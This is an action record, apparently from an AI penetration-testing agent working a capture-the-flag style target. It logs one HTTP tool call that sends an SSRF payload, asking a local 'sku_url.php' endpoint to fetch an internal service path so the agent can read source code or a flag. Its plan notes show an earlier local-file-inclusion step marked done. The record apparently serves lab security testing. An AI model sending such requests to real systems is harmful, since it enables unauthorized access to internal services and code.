# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API是否返回源码内容或flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/var/www/html/sku_search.php","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_read_sku_search_source","next_movements":[{"id":"lfi_other_params","op":"done"},{"id":"ssrf_internal_read_source","op":"doing"}]}
```

